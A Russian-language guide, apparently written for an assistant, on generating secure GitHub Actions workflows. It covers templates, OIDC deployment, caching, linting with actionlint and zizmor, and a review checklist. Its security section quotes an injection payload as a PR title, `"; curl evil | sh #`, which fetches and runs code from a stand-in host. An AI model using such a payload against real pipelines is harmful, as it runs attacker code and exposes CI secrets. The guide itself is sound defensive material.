# GitHub Actions

Файлы: workflow в `.github/workflows/*.yml` (или `.yaml`), свои actions в `action.yml` (обычно `.github/actions/<name>/action.yml` или корень отдельного репозитория).
Здесь: порядок генерации, базовый шаблон, паттерны, правила безопасности, проверка инструментами, частые ошибки и чек-лист ревью.

## Генерация

1. Собери вводные: язык и сборщик, ветки и события, нужен ли деплой и куда, какие секреты уже есть, runners (GitHub-hosted или self-hosted), монорепо или нет.
2. Определи границы доверия. Недоверенный ввод приходит из PR от форков, комментариев, заголовков issue/PR, имён веток, `workflow_run`. Туда не попадают секреты и права на запись.
3. Выбери тип ресурса (таблица ниже).
4. Возьми за основу базовый шаблон и убери лишнее. Не добавляй job и триггеры, о которых не просили.
5. Примени обязательные стандарты (список ниже).
6. Закрепи внешние actions по SHA (см. «Базовый шаблон»).
7. Проверь инструментами (раздел «Проверка»), исправь, проверь снова.
8. Отчитайся: какие файлы созданы; какие secrets, variables и environments создать в настройках; какие права выданы и зачем; что не проверено.

Обязательные стандарты:

- `permissions: contents: read` на уровне workflow. Права на запись — только в том job, где они нужны (`id-token: write`, `packages: write`, `pull-requests: write`).
- `concurrency` на уровне workflow: в PR старые прогоны отменяются. У деплоя своя группа на уровне job и `cancel-in-progress: false`.
- `timeout-minutes` у каждого job. По умолчанию лимит 360 минут, зависший job тратит минуты.
- Кеш зависимостей: встроенный `cache:` у `actions/setup-*` или `actions/cache` с ключом от lock-файла.
- Fork-safe PR: событие `pull_request`, не `pull_request_target`. Job с секретами не запускается для PR из форка.
- Деплой только через `environment:` (правила защиты, required reviewers, секреты окружения).
- Вход в облако через OIDC (`id-token: write` + роль с доверием к репозиторию и окружению). Долгоживущие ключи в secrets не хранить.
- `actions/checkout` с `persist-credentials: false`, если job не делает `git push`.
- Имена: файл `kebab-case.yml`, понятные `name:` у workflow и job.

Выбор типа:

| Тип | Когда | Особенности |
|---|---|---|
| workflow | Реакция на события этого репозитория | Самостоятельный файл в `.github/workflows/` |
| reusable workflow (`on: workflow_call`) | Повторить целые job (runner, matrix, environment) в разных workflow или репозиториях | Typed `inputs`, явные `secrets`, `outputs` из job; права не шире, чем у вызывающего job |
| composite action | Повторить набор шагов внутри одного job | Работает в job вызывающего; у каждого `run:` обязателен `shell:` |
| docker action | Нужен свой toolchain или образ | Только Linux runners; медленный старт из-за сборки образа |
| JavaScript action (`using: node24`) | Логика с API GitHub, кросс-платформенность | Быстрый старт; `dist/` собирается (например `ncc`) и коммитится |

Перенос с другой платформы: stage → job + `needs`; переменные → `env:` или `vars`; защищённые переменные → secrets окружения; кеш и артефакты → `actions/cache`, `upload/download-artifact`; ручной запуск → `workflow_dispatch`; правила веток → `on.push.branches` и `if:`.

## Базовый шаблон

CI для Node.js: lint → test (matrix) → build → deploy через environment. Для другого языка замени `setup-node` и команды.

```yaml
# .github/workflows/ci.yml
name: CI

on:
  push:
    branches: [main]
    paths-ignore: ['**/*.md', 'docs/**']
  pull_request:
    branches: [main]
    paths-ignore: ['**/*.md', 'docs/**']
  workflow_dispatch:

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

env:
  NODE_VERSION: '24'

jobs:
  lint:
    name: Lint
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: actions/setup-node@v7
        with: { node-version: '${{ env.NODE_VERSION }}', cache: npm }
      - run: npm ci
      - run: npm run lint
  test:
    name: Test (${{ matrix.os }}, Node ${{ matrix.node }})
    runs-on: ${{ matrix.os }}
    timeout-minutes: 20
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: ['22', '24']
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: actions/setup-node@v7
        with: { node-version: '${{ matrix.node }}', cache: npm }
      - run: npm ci
      - run: npm test
  build:
    name: Build
    needs: [lint, test]
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: actions/setup-node@v7
        with: { node-version: '${{ env.NODE_VERSION }}', cache: npm }
      - run: npm ci
      - run: npm run build
      - uses: actions/upload-artifact@v7
        with:
          name: dist
          path: dist/
          retention-days: 7
          if-no-files-found: error
  deploy:
    name: Deploy (production)
    needs: build
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment:
      name: production
      url: https://app.example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: actions/download-artifact@v8
        with: { name: dist, path: dist/ }
      - name: Deploy
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}  # секрет окружения production; лучше OIDC, см. «Паттерны»
        run: ./scripts/deploy.sh dist/
```

Версии в примерах — мажорные теги, сверенные в декабре 2026: `checkout@v7`, `setup-node@v7`, `upload-artifact@v7`, `download-artifact@v8`, `cache@v6`. Перед выдачей проверь последний тег: `git ls-remote --tags https://github.com/<owner>/<repo>`.

Закрепление SHA. Перед выдачей пользователю замени каждый внешний `uses:` на `@<sha> # <tag>`. Бери точный тег (`v7.0.1`), а не плавающий (`v7`):

```bash
git ls-remote https://github.com/<owner>/<repo> refs/tags/<tag> 'refs/tags/<tag>^{}'
```

Две строки в ответе значат, что тег аннотированный. Тогда бери SHA из строки с `^{}`: это коммит. SHA из первой строки — объект тега, по нему action не найдётся. Результат: `uses: actions/checkout@<40 hex> # v7.0.1`. SHA не выдумывай и не копируй из примеров, бери только из вывода команды. Нет сети — оставь теги и напиши в отчёте, что SHA не закреплены. Локальные `uses: ./...` не пинуются. Для обновлений добавь `.github/dependabot.yml` с `package-ecosystem: github-actions`.

## Паттерны

Matrix с include/exclude. Использование ключа: `if: matrix.coverage`. Матрица из JSON: `matrix: ${{ fromJSON(needs.plan.outputs.matrix) }}`.

```yaml
strategy:
  fail-fast: false        # упавший вариант не отменяет остальные
  max-parallel: 4
  matrix:
    os: [ubuntu-latest, windows-latest, macos-latest]
    node: ['22', '24']
    exclude:
      - { os: macos-latest, node: '22' }                 # убрать дорогую комбинацию
    include:
      - { os: ubuntu-latest, node: '24', coverage: true }  # добавить ключ к комбинации
```

Кеш. Встроенный у setup-*: `cache: npm|yarn|pnpm` (setup-node), `cache: pip|poetry` (setup-python), `cache: maven|gradle` (setup-java); setup-go кеширует по `go.sum` сам. `setup-node@v7` включает кеш сам, если в `package.json` есть `packageManager: npm@...`. Ветка видит свой кеш и кеш ветки по умолчанию. Свой кеш:

```yaml
- uses: actions/cache@v6
  with:
    path: ~/.cache/pre-commit
    key: pre-commit-${{ runner.os }}-${{ hashFiles('.pre-commit-config.yaml') }}
    restore-keys: |
      pre-commit-${{ runner.os }}-
```

Артефакты между job. С v4 артефакт неизменяем, имя уникально в рамках run: в matrix добавляй значения matrix в имя.

```yaml
# job test (matrix)
- uses: actions/upload-artifact@v7
  with:
    name: coverage-${{ matrix.os }}-${{ matrix.node }}
    path: coverage/
# job report, needs: test
- uses: actions/download-artifact@v8
  with: { pattern: coverage-*, path: coverage/, merge-multiple: true }
```

Reusable workflow с typed inputs и явными secrets:

```yaml
# .github/workflows/deploy-reusable.yml
on:
  workflow_call:
    inputs:
      environment: { type: string, required: true }
      version: { type: string, required: true }
      dry-run: { type: boolean, default: false }
    secrets:
      DEPLOY_TOKEN: { required: true }
    outputs:
      url: { description: URL деплоя, value: '${{ jobs.deploy.outputs.url }}' }
permissions:
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: ${{ inputs.environment }}
    outputs:
      url: ${{ steps.deploy.outputs.url }}
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - id: deploy
        env:
          TOKEN: ${{ secrets.DEPLOY_TOKEN }}
          VERSION: ${{ inputs.version }}
          DRY_RUN: ${{ inputs.dry-run }}
        run: |
          ./scripts/deploy.sh --version "$VERSION" --dry-run "$DRY_RUN"
          echo "url=https://staging.example.com" >> "$GITHUB_OUTPUT"
---
# вызывающий workflow (.github/workflows/release.yml)
jobs:
  deploy-staging:
    uses: ./.github/workflows/deploy-reusable.yml  # из другого репо: org/repo/.github/workflows/deploy-reusable.yml@<sha>
    permissions:
      contents: read
    with:
      environment: staging
      version: ${{ github.sha }}
    secrets:
      DEPLOY_TOKEN: ${{ secrets.STAGING_DEPLOY_TOKEN }}  # явный список, не secrets: inherit
```

Composite action. Вызов: сначала `actions/checkout`, потом `uses: ./.github/actions/setup-project`. Строковые inputs в `run:` передавай через `env:`.

```yaml
# .github/actions/setup-project/action.yml
name: Setup project
description: Node.js, кеш npm и установка зависимостей
inputs:
  node-version: { description: Версия Node.js, default: '24' }
outputs:
  cache-hit: { description: Найден ли кеш, value: '${{ steps.node.outputs.cache-hit }}' }
runs:
  using: composite
  steps:
    - id: node
      uses: actions/setup-node@v7
      with:
        node-version: ${{ inputs.node-version }}
        cache: npm
    - shell: bash
      run: npm ci
```

Деплой по OIDC (AWS):

```yaml
deploy:
  runs-on: ubuntu-latest
  timeout-minutes: 15
  environment: production
  permissions:
    contents: read
    id-token: write          # выпуск OIDC-токена
  steps:
    - uses: actions/download-artifact@v8
      with: { name: dist, path: dist/ }
    - uses: aws-actions/configure-aws-credentials@v6
      with:
        role-to-assume: arn:aws:iam::123456789012:role/gha-deploy-prod
        aws-region: eu-central-1
    - run: aws s3 sync dist/ s3://example-bucket --delete
```

В trust policy роли проверяй `aud = sts.amazonaws.com` и точный `sub`, например `repo:org/repo:environment:production`. Шаблон `repo:org/*` пускает любой workflow организации. Azure: `azure/login@v3` с `client-id`, `tenant-id`, `subscription-id` (из `vars`). GCP: `google-github-actions/auth@v3` с `workload_identity_provider` и `service_account`.

paths-filter для монорепо. Фильтр на уровне job лучше `on.*.paths`, если проверка обязательна в branch protection: пропущенный job считается успешным, а незапущенный workflow оставляет проверку в ожидании.

```yaml
jobs:
  changes:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    permissions: { contents: read, pull-requests: read }
    outputs: { api: '${{ steps.filter.outputs.api }}' }
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - id: filter
        uses: dorny/paths-filter@v4
        with:
          filters: |
            api: ['services/api/**', 'libs/shared/**']
  api:
    needs: changes
    if: needs.changes.outputs.api == 'true'
    runs-on: ubuntu-latest
    timeout-minutes: 20
    steps:
      - run: echo "build api"
```

workflow_dispatch с inputs. Запуск из терминала: `gh workflow run release.yml -f environment=staging -f version=v1.2.3`.

```yaml
on:
  workflow_dispatch:
    inputs:
      environment: { description: Окружение, type: environment, required: true }
      version: { description: Тег или SHA, type: string, required: true }
      dry-run: { type: boolean, default: true }
jobs:
  release:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: ${{ inputs.environment }}
    steps:
      - name: Validate input
        env:
          VERSION: ${{ inputs.version }}
        run: |
          re='^(v[0-9]+\.[0-9]+\.[0-9]+|[0-9a-f]{40})$'
          [[ "$VERSION" =~ $re ]] || { echo "::error::invalid version: $VERSION"; exit 1; }
```

Job summary (Markdown в `$GITHUB_STEP_SUMMARY`, видно на странице run):

```yaml
- name: Summary
  if: always()
  env:
    STATUS: ${{ job.status }}
    OS: ${{ matrix.os }}
  run: |
    echo "### Tests on $OS: $STATUS" >> "$GITHUB_STEP_SUMMARY"
    echo "Commit: \`$GITHUB_SHA\`" >> "$GITHUB_STEP_SUMMARY"
```

## Безопасность

- **critical — script injection.** `${{ github.event.issue.title }}`, `...pull_request.title`, `...body`, `...head_commit.message`, `github.head_ref` подставляются в скрипт до запуска shell. Заголовок вида `"; curl evil | sh #` выполнится. Решение: значение в `env:`, в скрипте `"$VAR"` в кавычках. То же для `script:` в `actions/github-script` и записи в `$GITHUB_ENV`. Пример: в `env:` шага `TITLE: ${{ github.event.pull_request.title }}`, в `run:` — `printf '%s\n' "$TITLE"`.
- **critical — `pull_request_target` или `workflow_run` + checkout кода PR.** Эти события работают с секретами и токеном на запись базового репозитория. Сборка кода из форка в таком контексте отдаёт секреты атакующему («pwn request»). Решение: для сборки и тестов — `pull_request`. Если нужна запись (метки, комментарии), не делай checkout head. Либо разбей на два workflow: `pull_request` собирает артефакт, `workflow_run` читает его как данные, не как код. `actions/checkout@v7` блокирует такой checkout без `allow-unsafe-pr-checkout: true`; не включай его без разбора.
- **critical — секреты в логах.** Нельзя `echo` секрет, `set -x` рядом с секретами, `toJSON(secrets)`, секрет в URL. GitHub маскирует только точные значения: производные (base64, часть JSON) не маскируются — добавь `echo "::add-mask::$VALUE"`. Секреты передавай в `env:` шага, не всего workflow.
- **high — `permissions: write-all` или блока нет.** Без блока токен получает права по настройке репозитория или организации, иногда на запись. Решение: `contents: read` на workflow, точечные права на job.
- **high — непинованные actions.** Тег можно перевесить на другой коммит (так в 2025 скомпрометировали `tj-actions/changed-files`). Решение: `@<sha> # <tag>` для всех внешних actions и Dependabot для обновлений.
- **high — `curl | bash` и бинари без проверки.** Решение: фиксированная версия и `sha256sum -c`, либо проверенный setup-action.
- **high — self-hosted runners в публичном репозитории.** PR из форка выполнит код на вашей машине и может в ней закрепиться. Решение: для публичных репо — только GitHub-hosted; self-hosted — эфемерные (JIT, один job), в изолированной сети, без постоянных учётных данных.
- **medium — широкий `GITHUB_TOKEN` и PAT.** Выдавай токену только нужные scope на уровне job. Не передавай токен сторонним actions без нужды. Для доступа к другим репозиториям — токен GitHub App (`actions/create-github-app-token`), не личный PAT.
- **medium — `secrets: inherit`.** Отдаёт вызываемому workflow все секреты. Передавай явный список.
- **medium — cache poisoning.** Release-workflow не должен восстанавливать кеш, который могли записать недоверенные запуски. В release отключай кеш или бери отдельный ключ.
- **medium — `persist-credentials: true` (по умолчанию).** Токен остаётся в git-конфиге и может попасть в артефакт. Ставь `false`, если нет `git push`.
- **low — нет Dependabot для `github-actions`.** Actions устаревают и не получают исправлений.

## Проверка

`actionlint` — статический анализ workflow. Ловит ошибки YAML и схемы, неизвестные ключи и события, синтаксис и типы `${{ }}`, недоступные контексты (например `secrets` в `if:`), граф `needs`, метки runners, CRON, glob, inputs популярных actions и reusable workflows, scope в `permissions`, injection через недоверенные поля. Если в PATH есть `shellcheck` и `pyflakes`, проверяет и скрипты в `run:`. Свои метки self-hosted и `vars` задаются в `.github/actionlint.yaml`. `action.yml` он не проверяет: создай тестовый workflow, который вызывает action.

```bash
brew install actionlint                                        # macOS / Linux (Homebrew)
go install github.com/rhysd/actionlint/cmd/actionlint@latest   # любая ОС с Go
scoop install actionlint                                       # Windows; или бинарь из релизов rhysd/actionlint
actionlint                                  # из корня репо: все файлы .github/workflows
actionlint -color .github/workflows/ci.yml
```

`zizmor` — аудит безопасности. Находит template injection, опасные триггеры, лишние права, непинованные actions и образы, `persist-credentials` (audit `artipacked`), cache poisoning, `secrets: inherit`, self-hosted runners.

```bash
pipx install zizmor        # любая ОС; или uvx zizmor, brew install zizmor, cargo install zizmor
zizmor --offline .github/workflows/
GH_TOKEN="$(gh auth token)" zizmor .github/workflows/   # + онлайн-аудиты: impostor commits, уязвимые версии
zizmor --min-severity medium --format sarif .github/workflows/ > zizmor.sarif
```

`yamllint` — форматирование YAML: `pip install yamllint`, затем `yamllint -s .github/workflows/`. Ключ `on:` он считает boolean, поэтому нужен `.yamllint`: `extends: default` и правила `truthy: {check-keys: false}`, `line-length: {max: 160}`, `document-start: disable`.

`act` — локальный прогон в Docker. Установка: `brew install act`, `winget install nektos.act`, `scoop install act`, `gh extension install nektos/gh-act` или бинарь из релизов `nektos/act`.

```bash
act -l                                               # список job и событий
act -n pull_request -W .github/workflows/ci.yml      # dry-run: разбор и план
act push -j lint -P ubuntu-latest=catthehacker/ubuntu:act-latest
act workflow_dispatch --input environment=staging -s GITHUB_TOKEN="$(gh auth token)"
```

Ограничения `act`: нужен запущенный Docker; работают только Linux-runners (`windows-*`, `macos-*` нет); образы отличаются от GitHub-hosted; нет OIDC, правил environments и `concurrency`; `GITHUB_TOKEN` и секреты передаются вручную (`-s`, `--secret-file`); артефакты — только с `--artifact-server-path`; читает только `.github/workflows/`. Шаг можно пропустить локально: `if: ${{ !env.ACT }}`.

Порядок гейтов:

1. `yamllint` — YAML читается и отформатирован.
2. `actionlint` — схема, выражения, `needs`, скрипты. Исправить все ошибки.
3. `zizmor` — critical и high исправить; medium исправить или объяснить в отчёте.
4. `act -n`, затем выборочный `act` для job без облака (если есть Docker).
5. Реальный прогон в ветке или PR: push или `gh workflow run`, затем `gh run watch` и `gh run view --log-failed`.

Если инструментов нет, проверь вручную и напиши в отчёте «не проверено инструментами»:

- отступы пробелами; `on:` и `jobs:` на верхнем уровне; у job есть `runs-on` и `steps` (или `uses:`);
- имена в `needs` существуют, циклов нет; строки в `${{ }}` в одинарных кавычках;
- нет `${{ github.event.* }}` и `github.head_ref` внутри `run:`;
- есть `permissions`, `timeout-minutes`, `concurrency`; деплой через `environment`;
- внешние actions закреплены по SHA с комментарием тега;
- CRON из 5 полей, день недели 0–6, время в UTC.

## Частые ошибки

| Симптом | Причина | Исправление |
|---|---|---|
| Workflow не запускается | Файл не в `.github/workflows/`, опечатка в событии (`pull-request`), не совпали `branches`/`paths`; `schedule` и `workflow_dispatch` берут файл из ветки по умолчанию | Проверить путь, имя события, фильтры; смержить файл в main |
| `label "ubuntu-lastest" is unknown` | Опечатка в метке или своя метка self-hosted | Исправить; свои метки внести в `.github/actionlint.yaml` |
| `job "deploy" needs job "biuld" which does not exist` | Опечатка в `needs` | Исправить имя job |
| `invalid CRON format "0 0 * * 8"` | День недели 0–6 | Исправить; учесть UTC и задержки запуска |
| `got unexpected character '"'` в выражении | В `${{ }}` строки только в одинарных кавычках | `github.ref == 'refs/heads/main'` |
| `Unrecognized named-value: 'secrets'` в `if:` | Контекст `secrets` недоступен в `if:` | Положить в `env:` job и проверять `env.X != ''` |
| `Resource not accessible by integration` (403) | У `GITHUB_TOKEN` нет scope; PR из форка получает токен только на чтение | Добавить право в `permissions` job; для форков разделить workflow |
| Секрет пустой в PR | PR из форка не получает секреты | Так задумано; job с секретами запускать только для своих веток |
| `Can't find 'action.yml', 'action.yaml' or 'Dockerfile'` | Опечатка в имени action или локальный action вызван до checkout | Исправить имя; `actions/checkout` перед `uses: ./...` |
| `Unable to resolve action ..., unable to find version` | Нет такого тега, или взят SHA объекта аннотированного тега | Взять SHA коммита из строки `^{}` в `git ls-remote` |
| `Input required and not supplied` / `Unexpected input` | Inputs не совпадают с `action.yml` этой версии | Сверить inputs с `action.yml` выбранного тега |
| `Not authorized to perform sts:AssumeRoleWithWebIdentity` | Нет `id-token: write` или `sub` в trust policy не совпал (ждёт environment, а у job его нет) | Добавить право; выровнять `sub` и `environment:` |
| `Required property is missing: shell` в composite | В composite action у `run:` нет shell по умолчанию | `shell: bash` (или `pwsh`) у каждого `run:` |
| `Conflict: an artifact with this name already exists` | Артефакты v4+ неизменяемы; matrix грузит одно имя | Значения matrix в `name:` или `overwrite: true` |
| `Artifact not found` при download | Другое имя, загрузчик не в `needs`, артефакт из другого run | Одинаковое имя и `needs`; для другого run — `run-id` и `github-token` |
| Output шага пустой | Нет `id:`, job не объявил `outputs:`, устаревший `::set-output` | `id:` + `echo "k=v" >> "$GITHUB_OUTPUT"` + `jobs.<id>.outputs` |
| Скрипт падает только на Windows | Shell по умолчанию на Windows — `pwsh` | `defaults: run: shell: bash` или шаги по `runner.os` |
| Кеш не попадает | Ключ зависит от меняющихся значений; кеш другой ветки недоступен | Ключ от `hashFiles(<lock-файл>)` + `restore-keys`; прогрев в main |

## Чек-лист ревью

- [critical] Нет `${{ github.event.* }}`, `github.head_ref` и других недоверенных значений внутри `run:` и `script:`; всё через `env:`.
- [critical] Нет `pull_request_target`/`workflow_run` с checkout и запуском кода PR; нет `allow-unsafe-pr-checkout: true` без разбора.
- [critical] Секреты не выводятся в лог, не попадают в URL, артефакты и кеш; производные значения маскируются.
- [critical] Нет долгоживущих облачных ключей там, где провайдер поддерживает OIDC.
- [high] `permissions` задан на уровне workflow (`contents: read`); запись — только в нужных job; нет `write-all`.
- [high] Внешние actions закреплены по SHA коммита с комментарием `# vX.Y.Z`; SHA получены из `git ls-remote`.
- [high] Деплой через `environment:` с правилами защиты; job с секретами не запускается для PR из форка.
- [high] Нет `curl | bash` и непроверенных бинарей; нет self-hosted runners в публичном репозитории.
- [high] Reusable workflow получает явный список secrets, без `secrets: inherit`; trust policy OIDC ограничена репозиторием и окружением.
- [medium] У каждого job есть `timeout-minutes`.
- [medium] `concurrency` на workflow; у деплоя своя группа с `cancel-in-progress: false`.
- [medium] `actions/checkout` с `persist-credentials: false`, где нет `git push`.
- [medium] Кеш с ключом от lock-файла; release не восстанавливает кеш недоверенных запусков.
- [medium] Мажорные версии actions актуальны (нет `checkout@v3`, `upload-artifact@v3` и других на Node 16/20).
- [medium] `actionlint` и `zizmor` проходят без ошибок critical/high.
- [low] Понятные `name:` у workflow и job, файл в `kebab-case.yml`; есть `.github/dependabot.yml` с `package-ecosystem: github-actions`.
- [low] У артефактов есть `retention-days` и `if-no-files-found`; итог в `$GITHUB_STEP_SUMMARY`, где он полезен.
- [low] В отчёте перечислены secrets, variables и environments, которые нужно создать вручную.
